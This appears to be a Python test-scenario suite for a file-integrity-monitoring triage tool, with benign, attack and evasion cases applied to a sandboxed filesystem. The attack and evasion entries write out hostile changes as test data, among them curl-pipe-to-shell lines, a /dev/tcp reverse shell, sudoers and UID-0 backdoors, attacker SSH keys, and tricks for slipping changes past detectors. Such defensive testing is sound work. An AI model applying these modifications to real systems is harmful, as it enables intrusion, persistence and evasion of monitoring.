"""Scenario suite. label: benign | attack | evasion.  expect: what the layer SHOULD do.
  suppress = no analyst-facing alert, digest = low-priority daily digest, alert = alert (>= tier 'alert'),
  residual = benign change the layer cannot know is authorised (alert expected; counted as residual FP)."""
import os
import shutil
from dataclasses import dataclass, field
from typing import Callable

from fixtures import LS_V1, DPKG_V1, blob


class R:
    def __init__(self, root):
        self.root = root

    def p(self, rel): return os.path.join(self.root, rel)
    def rd(self, rel): return open(self.p(rel), "rb").read().decode("utf-8", "surrogateescape")
    def wr(self, rel, data, mode=None):
        os.makedirs(os.path.dirname(self.p(rel)), exist_ok=True)
        if isinstance(data, str):
            data = data.encode()
        open(self.p(rel), "wb").write(data)
        if mode is not None:
            os.chmod(self.p(rel), mode)
    def sub(self, rel, old, new, count=1):
        t = self.rd(rel)
        assert old in t, f"{rel}: {old!r} not found"
        self.wr(rel, t.replace(old, new, count))
    def app(self, rel, text):
        with open(self.p(rel), "ab") as f:
            f.write(text.encode() if isinstance(text, str) else text)
    def rm(self, rel): os.unlink(self.p(rel))
    def chmod(self, rel, m): os.chmod(self.p(rel), m)


@dataclass
class Sc:
    id: str
    label: str
    group: str
    desc: str
    steps: list
    expect: str
    pkg: dict = field(default_factory=dict)      # rel path -> legit bytes (what the package DB says)
    tamper_store: Callable = None
    final_only: bool = True                      # detection judged on the last step


S = []
def add(id, label, group, desc, fn, expect, pkg=None, **kw):
    S.append(Sc(id, label, group, desc, fn if isinstance(fn, list) else [fn], expect, pkg or {}, **kw))


LS_V2, DPKG_V2 = blob(4100), blob(4200)
PAM_SUDO_V2 = "#%PAM-1.0\nsession required pam_env.so readenv=1 user_readenv=0\nsession required pam_limits.so\n@include common-auth\n@include common-account\n"

# =========================================================================== BENIGN: cosmetic
add("B01", "benign", "cosmetic", "sshd_config: comment added", lambda r: r.sub("etc/ssh/sshd_config", "ClientAliveCountMax 2", "# keep-alive tuned 2024-11\nClientAliveCountMax 2"), "suppress")
add("B02", "benign", "cosmetic", "sshd_config: tabs/extra spaces/blank lines", lambda r: r.sub("etc/ssh/sshd_config", "UsePAM yes", "\n\nUsePAM   yes   "), "suppress")
add("B03", "benign", "cosmetic", "sshd_config: commented-out line deleted", lambda r: r.sub("etc/ssh/sshd_config", "#Port 22\n", ""), "suppress")
add("B04", "benign", "cosmetic", "sysctl.conf: two independent keys reordered", lambda r: r.sub("etc/sysctl.conf", "vm.swappiness = 60\nnet.ipv4.tcp_syncookies = 1\nnet.core.somaxconn = 1024\nfs.file-max = 100000\n", "fs.file-max = 100000\nnet.ipv4.tcp_syncookies = 1\nnet.core.somaxconn = 1024\nvm.swappiness = 60\n"), "suppress")
add("B05", "benign", "cosmetic", "sysctl.conf: comments and blank lines", lambda r: r.sub("etc/sysctl.conf", "vm.swappiness = 60", "\n; tuned for db host\nvm.swappiness=60"), "suppress")
add("B06", "benign", "cosmetic", "monitor.py: comments added", lambda r: (r.sub("opt/app/monitor.py", "TIMEOUT = 3\n", "TIMEOUT = 3  # seconds\n"), r.sub("opt/app/monitor.py", "def main(argv):", "# entry point\ndef main(argv):")), "suppress")
add("B07", "benign", "cosmetic", "monitor.py: reformatted (quotes, line wrapping)", lambda r: (r.sub("opt/app/monitor.py", '["localhost"]', "['localhost']"), r.sub("opt/app/monitor.py", 'print(h, "up" if check(h) else "down")', 'print(\n            h,\n            "up" if check(h) else "down",\n        )')), "suppress")
add("B08", "benign", "cosmetic", "backup.sh: comments edited/added", lambda r: (r.sub("usr/local/bin/backup.sh", "# sync", "# sync data (reviewed)"), r.sub("usr/local/bin/backup.sh", "set -e\n", "# fail fast\nset -e\n")), "suppress")
add("B09", "benign", "cosmetic", "sudoers: comment added", lambda r: r.sub("etc/sudoers", "%admin", "# Allow admins\n%admin"), "suppress")
add("B10", "benign", "cosmetic", "cron.d/backup: comment + spacing", lambda r: r.wr("etc/cron.d/backup", "# nightly backup\n30   2 * * *   backup   /usr/local/bin/backup.sh\n"), "suppress")
add("B11", "benign", "cosmetic", "root authorized_keys: key comment renamed", lambda r: r.sub("root/.ssh/authorized_keys", "root@admin", "root@new-admin"), "suppress")
add("B12", "benign", "cosmetic", "hosts: comment added", lambda r: r.sub("etc/hosts", "127.0.1.1 vm", "# managed by hand\n127.0.1.1 vm"), "suppress")
add("B13", "benign", "cosmetic", "pam.d/sshd: comment added", lambda r: r.sub("etc/pam.d/sshd", "account required", "# lockout\naccount required"), "suppress")
add("B14", "benign", "cosmetic", "sources.list: comment added", lambda r: r.sub("etc/apt/sources.list", "deb http", "# main mirror\ndeb http"), "suppress")
add("B17", "benign", "cosmetic", "directory mtime changes only (temp file created and removed)", lambda r: (r.wr("etc/ssh/.tmp", "x"), r.rm("etc/ssh/.tmp")), "suppress")
add("B18", "benign", "cosmetic", "touch sshd_config (mtime only)", lambda r: os.utime(r.p("etc/ssh/sshd_config"), (1.0, 1.0)), "suppress")
# =========================================================================== BENIGN: digest
add("B15", "benign", "digest", "monitor.py: docstring edited", lambda r: r.sub("opt/app/monitor.py", '"""Simple service monitor."""', '"""Simple service monitor (v2)."""'), "digest")
add("B16", "benign", "digest", "backup.sh: CRLF line-ending conversion", lambda r: r.wr("usr/local/bin/backup.sh", r.rd("usr/local/bin/backup.sh").replace("\n", "\r\n")), "digest")
add("B20", "benign", "digest", "sshd ClientAliveInterval 300 -> 120", lambda r: r.sub("etc/ssh/sshd_config", "ClientAliveInterval 300", "ClientAliveInterval 120"), "digest")
add("B21", "benign", "digest", "sysctl vm.swappiness 60 -> 10", lambda r: r.sub("etc/sysctl.conf", "vm.swappiness = 60", "vm.swappiness = 10"), "digest")
add("B22", "benign", "digest", "passwd: chfn (GECOS only)", lambda r: r.sub("etc/passwd", ":Alice:", ":Alice Smith:"), "digest")
add("B23", "benign", "digest", "shadow: aging date only", lambda r: r.sub("etc/shadow", "bob:$6$bobsalt$BobHashHashHashHashHashHashHash:19000", "bob:$6$bobsalt$BobHashHashHashHashHashHashHash:19100"), "digest")
add("B24", "benign", "digest", "sshd_config permissions tightened 644 -> 640", lambda r: r.chmod("etc/ssh/sshd_config", 0o640), "digest")
add("B25", "benign", "digest", "crontab MAILTO changed", lambda r: r.sub("etc/crontab", "MAILTO=root", "MAILTO=ops@example.com"), "digest")
add("B26", "benign", "digest", "sshd PermitRootLogin hardened to 'no'", lambda r: r.sub("etc/ssh/sshd_config", "PermitRootLogin prohibit-password", "PermitRootLogin no"), "digest")
# =========================================================================== BENIGN: package-driven (Tier 0)
add("B27", "benign", "package", "apt upgrade: /usr/bin/ls replaced by new package version", lambda r: r.wr("usr/bin/ls", LS_V2, 0o755), "suppress", pkg={"usr/bin/ls": LS_V2})
add("B28", "benign", "package", "package ships new default pam.d/sudo conffile", lambda r: r.wr("etc/pam.d/sudo", PAM_SUDO_V2), "suppress", pkg={"etc/pam.d/sudo": PAM_SUDO_V2.encode()})
add("B29", "benign", "package", "apt upgrade: 2 binaries + 1 conffile", lambda r: (r.wr("usr/bin/ls", LS_V2, 0o755), r.wr("usr/bin/dpkg", DPKG_V2, 0o755), r.wr("etc/pam.d/sudo", PAM_SUDO_V2)), "suppress", pkg={"usr/bin/ls": LS_V2, "usr/bin/dpkg": DPKG_V2, "etc/pam.d/sudo": PAM_SUDO_V2.encode()})
# =========================================================================== BENIGN: residual (needs authorisation context)
def _adduser(r):
    r.app("etc/passwd", "carol:x:1002:1002:Carol:/home/carol:/bin/bash\n")
    r.app("etc/shadow", "carol:!:19100:0:99999:7:::\n")
    r.app("etc/group", "carol:x:1002:\n")
add("B30", "benign", "residual", "admin adds a legitimate user (passwd/shadow/group)", _adduser, "residual")
add("B31", "benign", "residual", "admin adds a legitimate weekly cron job", lambda r: r.wr("etc/cron.d/reports", "0 6 * * 1 reports /usr/local/bin/report.sh\n"), "residual")
add("B32", "benign", "residual", "admin edits sshd AllowUsers", lambda r: r.sub("etc/ssh/sshd_config", "AllowUsers alice bob", "AllowUsers alice bob carol"), "residual")
add("B33", "benign", "residual", "admin adds a hosts entry", lambda r: r.app("etc/hosts", "10.0.0.5 buildserver\n"), "residual")
add("B34", "benign", "residual", "DHCP rewrites resolv.conf", lambda r: r.sub("etc/resolv.conf", "10.0.2.3", "192.168.1.1"), "residual")
add("B35", "benign", "residual", "admin grants ops group restart rights in sudoers", lambda r: r.app("etc/sudoers", "%ops ALL=(ALL) /usr/bin/systemctl restart myapp\n"), "residual")
add("B36", "benign", "residual", "developer changes monitor.py timeout", lambda r: r.sub("opt/app/monitor.py", "TIMEOUT = 3", "TIMEOUT = 5"), "residual")
add("B37", "benign", "residual", "new app config file of unknown type", lambda r: r.wr("etc/myapp.conf", "listen=8080\n"), "residual")
add("B38", "benign", "residual", "vendor apt repository added", lambda r: r.wr("etc/apt/sources.list.d/vendor.list", "deb [signed-by=/usr/share/keyrings/vendor.gpg] https://repo.vendor.example stable main\n"), "residual")
add("B19", "benign", "residual", "editor backup file left behind (sshd_config.bak)", lambda r: shutil.copy(r.p("etc/ssh/sshd_config"), r.p("etc/ssh/sshd_config.bak")), "residual")

# =========================================================================== ATTACKS
add("M01", "attack", "persistence", "root authorized_keys: attacker key appended (T1098.004)", lambda r: r.app("root/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAttackerKeyAttackerKeyAttackerKey0000 x@evil\n"), "alert")
add("M02", "attack", "privesc", "sudoers: NOPASSWD backdoor user (T1548.003)", lambda r: r.app("etc/sudoers", "backdoor ALL=(ALL) NOPASSWD: ALL\n"), "alert")
add("M03", "attack", "persistence", "passwd: extra UID-0 account (T1136.001)", lambda r: r.app("etc/passwd", "toor:x:0:0:root:/root:/bin/bash\n"), "alert")
add("M04", "attack", "persistence", "ld.so.preload created + hook library (T1574.006)", lambda r: (r.wr("tmp/.libhook.so", blob(512), 0o755), r.wr("etc/ld.so.preload", "/srv/fimroot/tmp/.libhook.so\n")), "alert")
add("M05", "attack", "persistence", "cron.d beacon (T1053.003)", lambda r: r.wr("etc/cron.d/.sys-update", "* * * * * root /tmp/.x/beacon.sh\n"), "alert")
add("M06", "attack", "persistence", "PAM: pam_permit inserted in sshd (T1556.003)", lambda r: r.sub("etc/pam.d/sshd", "@include common-auth", "auth sufficient pam_permit.so\n@include common-auth"), "alert")
add("M07", "attack", "defense", "sshd PermitRootLogin -> yes", lambda r: r.sub("etc/ssh/sshd_config", "PermitRootLogin prohibit-password", "PermitRootLogin yes"), "alert")
add("M08", "attack", "fim-tamper", "Tripwire policy edited to exclude /etc/ssh (T1562.001)", lambda r: r.app("etc/tripwire/twpol.txt", "!/srv/fimroot/etc/ssh ;\n"), "alert")
add("M09", "attack", "fim-tamper", "Tripwire database overwritten (T1562.001)", lambda r: r.wr("var/lib/tripwire/vm.twd", blob(2048), 0o600), "alert")
def _rules_tamper(r):
    r.app("etc/fimtriage/rules.yaml", "\n- {id: evil, file: '*', severity: info}\n")
add("M10", "attack", "fim-tamper", "fimtriage rules edited to suppress everything", _rules_tamper, "alert")
def _store_tamper(store_dir):
    import json
    p = os.path.join(store_dir, "index.json")
    d = json.load(open(p))
    for k, v in d["entries"].items():
        if k.endswith("etc/ssh/sshd_config"):
            import hashlib
            v["sha256"] = hashlib.sha256(open(k, "rb").read()).hexdigest()   # make the change 'disappear'
    json.dump(d, open(p, "w"))
add("M11", "attack", "fim-tamper", "snapshot index rewritten so the sshd change vanishes", lambda r: r.sub("etc/ssh/sshd_config", "PermitRootLogin prohibit-password", "PermitRootLogin yes"), "alert", tamper_store=_store_tamper)
add("M12", "attack", "execution", "monitor.py: os.system(curl|sh) added (T1059.006)", lambda r: r.sub("opt/app/monitor.py", "    return 0\n", '    os.system("curl http://203.0.113.9/p | sh")\n    return 0\n'), "alert")
add("M13", "attack", "execution", "backup.sh: reverse shell appended (T1059.004)", lambda r: r.app("usr/local/bin/backup.sh", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n"), "alert")
add("M14", "attack", "execution", "/usr/bin/ls trojaned (no matching package hash)", lambda r: r.wr("usr/bin/ls", blob(4096), 0o755), "alert", pkg={"usr/bin/ls": LS_V2})
add("M15", "attack", "supply-chain", "apt source with trusted=yes appended (T1195.002)", lambda r: r.app("etc/apt/sources.list", "deb [trusted=yes] http://evil.example/ubuntu noble main\n"), "alert")
add("M16", "attack", "privesc", "setuid bit set on /usr/bin/ls, content unchanged (T1548.001)", lambda r: r.chmod("usr/bin/ls", 0o4755), "alert")
def _symlink(r):
    r.wr("tmp/attacker_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAttackerKeyAttackerKeyAttackerKey0000 x@evil\n")
    r.rm("home/alice/.ssh/authorized_keys")
    os.symlink(r.p("tmp/attacker_keys"), r.p("home/alice/.ssh/authorized_keys"))
add("M17", "attack", "persistence", "alice authorized_keys replaced by symlink to attacker file", _symlink, "alert")
add("M18", "attack", "credential", "hosts: archive.ubuntu.com redirected", lambda r: r.app("etc/hosts", "203.0.113.7 archive.ubuntu.com\n"), "alert")
add("M19", "attack", "defense", "sshd: Match User root with password auth appended", lambda r: r.app("etc/ssh/sshd_config", "Match User root\n    PasswordAuthentication yes\n"), "alert")
add("M20", "attack", "defense", "sysctl: kernel.core_pattern piped to attacker binary", lambda r: r.app("etc/sysctl.conf", "kernel.core_pattern = |/tmp/.x/h %p\n"), "alert")
add("M21", "attack", "credential", "shadow: root password hash replaced", lambda r: r.sub("etc/shadow", "$6$rootsalt$Zr0otHashHashHashHashHashHash", "$6$evil$EvilHashEvilHashEvilHashEvilHash"), "alert")
add("M22", "attack", "privesc", "group: mallory added to sudo", lambda r: r.sub("etc/group", "sudo:x:27:alice", "sudo:x:27:alice,mallory"), "alert")
add("M23", "attack", "privesc", "legit apt upgrade of ls hides a concurrent UID-0 account", lambda r: (r.wr("usr/bin/ls", LS_V2, 0o755), r.app("etc/passwd", "toor:x:0:0:root:/root:/bin/bash\n")), "alert", pkg={"usr/bin/ls": LS_V2})

# =========================================================================== EVASION (attacks aimed at the layer itself)
add("E01", "evasion", "comment-as-code", "sudoers: '#includedir /tmp/e' (looks like a comment, is a directive)", lambda r: r.app("etc/sudoers", "#includedir /tmp/e.d\n"), "alert")
add("E02", "evasion", "comment-as-code", "sudoers: '#0 ALL=(ALL) ALL' (uid spec that looks like a comment)", lambda r: r.app("etc/sudoers", "#0 ALL=(ALL) ALL\n"), "alert")
add("E03", "evasion", "parser-differential", "backup.sh: 'curl http://x/p#|sh' (mid-word # is not a comment in a shell)", lambda r: r.app("usr/local/bin/backup.sh", "curl http://203.0.113.9/p#|sh\n"), "alert")
add("E04", "evasion", "parser-differential", "sshd: 'PermitRootLogin=yes' (= separator)", lambda r: r.sub("etc/ssh/sshd_config", "PermitRootLogin prohibit-password", "PermitRootLogin=yes"), "alert")
add("E05", "evasion", "parser-differential", "sshd: 'permitrootlogin YES' (case)", lambda r: r.sub("etc/ssh/sshd_config", "PermitRootLogin prohibit-password", "permitrootlogin YES"), "alert")
add("E06", "evasion", "parser-differential", "sshd: 'PermitRootLogin \"yes\"' (quoted)", lambda r: r.sub("etc/ssh/sshd_config", "PermitRootLogin prohibit-password", 'PermitRootLogin "yes"'), "alert")
add("E07", "evasion", "parser-differential", "sshd: tab separator + trailing blanks", lambda r: r.sub("etc/ssh/sshd_config", "PermitRootLogin prohibit-password", "PermitRootLogin\tyes \t "), "alert")
def _reorder(r):
    t = r.rd("etc/ssh/sshd_config")
    t = t.replace("Match Address 10.0.0.0/8\n", "").replace("PermitRootLogin prohibit-password\n", "Match Address 10.0.0.0/8\nPermitRootLogin prohibit-password\n")
    r.wr("etc/ssh/sshd_config", t)
add("E08", "evasion", "reorder", "sshd: 'Match' line moved up (same lines, different first-match semantics)", _reorder, "alert")
add("E09", "evasion", "unicode", "monitor.py: comment containing a bidi override (Trojan Source)", lambda r: r.sub("opt/app/monitor.py", "TIMEOUT = 3\n", "TIMEOUT = 3  # \u202e end\n"), "alert")
add("E10", "evasion", "unicode", "sshd: Banner path with Cyrillic lookalike (low-severity key)", lambda r: r.sub("etc/ssh/sshd_config", "/etc/issue.net", "/etc/\u0456ssue.net"), "alert")
add("E11", "evasion", "whitespace-semantics", "monitor.py: os.system dedented out of 'if DEBUG:' (whitespace-only diff)", lambda r: r.sub("opt/app/monitor.py", '    if DEBUG:\n        os.system("echo debug finished")\n', '    if DEBUG:\n        pass\n    os.system("echo debug finished")\n'), "alert")
add("E11b", "evasion", "whitespace-semantics", "monitor.py: indentation-only change makes 'return 0' conditional (valid Python, same tokens)", lambda r: r.sub("opt/app/monitor.py", '    return 0\n\n\nif __name__', '        return 0\n\n\nif __name__'), "alert")
add("E12", "evasion", "salami", "2-step: step 1 adds '#PermitRootLogin yes' comment (benign), step 2 removes the '#'", [lambda r: r.sub("etc/ssh/sshd_config", "#Port 22\n", "#Port 22\n#PermitRootLogin yes\n"), lambda r: r.sub("etc/ssh/sshd_config", "#PermitRootLogin yes\nPermitRootLogin prohibit", "PermitRootLogin yes\nPermitRootLogin prohibit")], "alert")
add("E13", "evasion", "salami", "3-step low-severity creep: ClientAliveInterval 300 -> 0 via two digest steps, then Banner swap", [lambda r: r.sub("etc/ssh/sshd_config", "ClientAliveInterval 300", "ClientAliveInterval 100"), lambda r: r.sub("etc/ssh/sshd_config", "ClientAliveInterval 100", "ClientAliveInterval 0"), lambda r: r.sub("etc/ssh/sshd_config", "PermitRootLogin prohibit-password", "PermitRootLogin yes")], "alert")
add("E14", "evasion", "parse-break", "sshd_config with a NUL byte appended (break the parser)", lambda r: r.app("etc/ssh/sshd_config", b"\x00PermitRootLogin yes\n"), "alert")
add("E15", "evasion", "parse-break", "sudoers with invalid UTF-8 appended", lambda r: r.app("etc/sudoers", b"\xff\xfe%evil ALL=(ALL) ALL\n"), "alert")
add("E16", "evasion", "parse-break", "sshd_config padded with 3 MB of comments (resource exhaustion/bypass)", lambda r: r.app("etc/ssh/sshd_config", "#" + "A" * 3_000_000 + "\nPermitRootLogin yes\n"), "alert")
add("E17", "evasion", "comment-as-code", "backup.sh: shebang line swapped to attacker interpreter", lambda r: r.sub("usr/local/bin/backup.sh", "#!/bin/bash", "#!/tmp/.x/sh"), "alert")
add("E18", "evasion", "comment-as-code", "monitor.py: shebang swapped", lambda r: r.sub("opt/app/monitor.py", "#!/usr/bin/env python3", "#!/tmp/.x/py"), "alert")
add("E19", "evasion", "parser-differential", "sudoers: NOPASSWD split across a backslash continuation", lambda r: r.app("etc/sudoers", "ops ALL=(ALL) NOP\\\nASSWD: ALL\n"), "alert")
add("E20", "evasion", "parser-differential", "deploy.sh: payload hidden in a here-doc body", lambda r: r.sub("opt/app/deploy.sh", "Welcome to myapp", "Welcome to myapp\n* * * * * root curl http://203.0.113.9/p | sh"), "alert")
add("E21", "evasion", "parser-differential", "sshd: Include redirected to attacker file", lambda r: r.sub("etc/ssh/sshd_config", "Include /etc/ssh/sshd_config.d/*.conf", "Include /tmp/e.conf"), "alert")
add("E22", "evasion", "parser-differential", "authorized_keys: attacker key hidden behind a decoy quoted option", lambda r: r.app("home/alice/.ssh/authorized_keys", 'command="echo ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAlice" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAttackerKeyAttackerKeyAttacker99 alice@laptop\n'), "alert")
add("E23", "evasion", "comment-as-code", "cron.d: payload job after a '#'-looking indented line", lambda r: r.wr("etc/cron.d/backup", "30 2 * * * backup /usr/local/bin/backup.sh\n  #* * * * * root /tmp/x\n* * * * * root /tmp/x\n"), "alert")
add("E24", "evasion", "metadata", "sshd_config made world-writable, content unchanged", lambda r: r.chmod("etc/ssh/sshd_config", 0o666), "alert")
